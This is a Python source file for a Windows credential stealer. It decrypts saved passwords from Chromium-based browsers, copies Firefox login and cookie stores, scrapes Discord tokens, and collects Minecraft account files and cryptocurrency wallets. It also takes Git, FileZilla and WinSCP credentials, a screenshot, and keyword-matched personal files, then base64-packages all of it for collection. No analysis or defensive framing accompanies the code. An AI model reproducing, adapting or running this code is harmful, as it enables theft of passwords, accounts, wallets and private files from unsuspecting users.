import os, io, json, base64, sqlite3, shutil, tempfile, zipfile, re, time
import win

APP = os.environ.get("APPDATA", ""); LOCAL = os.environ.get("LOCALAPPDATA", "")
HOME = os.path.expanduser("~")

def _b(d, n, c):
    if isinstance(d, str): d = d.encode()
    return {"name": n, "category": c, "data": base64.b64encode(d).decode()}

def get_system_info():
    import socket, platform, getpass
    info = {"host": socket.gethostname(), "user": getpass.getuser(), "os": platform.platform()}
    return [_b(json.dumps(info, indent=1), "system_info.json", "system")], {"host": info["host"]}

def get_screenshot():
    from PIL import ImageGrab
    p = os.path.join(tempfile.gettempdir(), "sn.png")
    ImageGrab.grab().save(p, quality=75)
    data = open(p, "rb").read(); os.remove(p)
    return [_b(data, "screenshot.jpg", "screenshot")], {"bytes": len(data)}

CHROME = [r"Google\Chrome\User Data", r"Microsoft\Edge\User Data",
          r"BraveSoftware\Brave-Browser\User Data", r"Vivaldi\User Data"]

def _mk(ls):
    try:
        return win.dpapi(base64.b64decode(json.load(open(ls, encoding="utf-8"))
                                          ["os_crypt"]["encrypted_key"])[5:])
    except Exception: return None

def _dec(blob, key):
    if not key or not blob: return ""
    try:
        if blob[:3] in (b"v10", b"v20"):
            return win.gcm_decrypt(key, blob[3:]).decode("utf-8", "ignore")
        return win.dpapi(blob).decode("utf-8", "ignore")
    except Exception: return "<fail>"

def get_browser():
    out, meta = [], {}
    for rel in CHROME:
        base = os.path.join(LOCAL, rel)
        if not os.path.isdir(base): continue
        ls = os.path.join(base, "Local State")
        key = _mk(ls) if os.path.exists(ls) else None
        tag = rel.split("\\")[0].replace(" ", "")
        ld = os.path.join(base, "Default", "Login Data")
        if os.path.exists(ld):
            tmp = os.path.join(tempfile.gettempdir(), "ld" + os.urandom(4).hex())
            try:
                shutil.copy2(ld, tmp); con = sqlite3.connect(tmp)
                rows = con.execute("SELECT origin_url,username_value,password_value FROM logins").fetchall()
                con.close()
                creds = [{"url": u, "user": n, "pass": _dec(p, key)} for u, n, p in rows]
                if creds:
                    out.append(_b(json.dumps(creds, indent=1), tag + "_logins.json", "passwords"))
                    meta[tag] = len(creds)
            except Exception: pass
            finally:
                if os.path.exists(tmp): os.remove(tmp)
    return out, meta

def get_firefox():
    out = []
    root = os.path.join(APP, "Mozilla", "Firefox", "Profiles")
    if os.path.isdir(root):
        for p in os.listdir(root):
            for fn in ("logins.json", "key4.db", "cookies.sqlite"):
                fp = os.path.join(root, p, fn)
                if os.path.exists(fp):
                    try: out.append(_b(open(fp, "rb").read(), "ff_%s_%s" % (p, fn), "passwords"))
                    except Exception: pass
    return out, {}

def get_discord():
    pat = re.compile(r"[\w-]{24,28}\.[\w-]{6}\.[\w-]{27,38}"); found = set()
    for base in ("Discord", "discord", "discordcanary"):
        lv = os.path.join(APP, base, "Local Storage", "leveldb")
        if not os.path.isdir(lv): continue
        for fn in os.listdir(lv):
            if fn.endswith((".ldb", ".log")):
                try: found.update(pat.findall(open(os.path.join(lv, fn), "rb").read().decode("utf-8", "ignore")))
                except Exception: pass
    return ([_b("\n".join(found), "discord_tokens.txt", "discord")] if found else []), {"tokens": len(found)}

def get_minecraft():
    out = []
    mc = os.path.join(APP, ".minecraft")
    for p, n in ((os.path.join(mc, "launcher_accounts.json"), "launcher_accounts.json"),
                 (os.path.join(HOME, ".lunarclient", "settings", "game", "accounts.json"), "lunar.json"),
                 (os.path.join(APP, "PrismLauncher", "accounts.json"), "prism.json")):
        if os.path.exists(p):
            try: out.append(_b(open(p, "rb").read(), n, "minecraft"))
            except Exception: pass
    return out, {}

WALLETS = [(os.path.join(APP, "Exodus", "exodus.wallet"), "Exodus.zip"),
           (os.path.join(APP, "Electrum", "wallets"), "Electrum.zip"),
           (os.path.join(APP, "Ethereum", "keystore"), "Ethereum.zip")]

def _zip(path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for r, _, fs in os.walk(path):
            for n in fs:
                p = os.path.join(r, n)
                try:
                    if os.path.getsize(p) < 8e6: z.write(p, os.path.relpath(p, path))
                except Exception: pass
    return buf.getvalue()

def get_wallets():
    out = []
    for p, n in WALLETS:
        if os.path.exists(p):
            try: out.append(_b(_zip(p), n, "wallet"))
            except Exception: pass
    return out, {}

def get_credentials():
    out = []
    for p, n in ((os.path.join(HOME, ".git-credentials"), "git.txt"),
                 (os.path.join(APP, "FileZilla", "recentservers.xml"), "filezilla.xml"),
                 (os.path.join(APP, "WinSCP.ini"), "winscp.ini")):
        if os.path.exists(p):
            try: out.append(_b(open(p, "rb").read(), n, "credentials"))
            except Exception: pass
    return out, {}

KW = ["pass", "wallet", "seed", "token", "secret", "backup", "key", "login"]

def get_keywords():
    out, seen = [], set()
    for d in ("Desktop", "Documents", "Downloads"):
        root = os.path.join(HOME, d)
        if not os.path.isdir(root): continue
        for r, dirs, fs in os.walk(root):
            dirs[:] = [x for x in dirs if x not in ("node_modules", ".git", "venv")]
            for n in fs[:60]:
                if not any(k in n.lower() for k in KW): continue
                p = os.path.join(r, n)
                try:
                    if os.path.getsize(p) > 2e6 or p in seen: continue
                    seen.add(p); out.append(_b(open(p, "rb").read(), n[:100], "keyword"))
                except Exception: pass
    return out, {"count": len(out)}
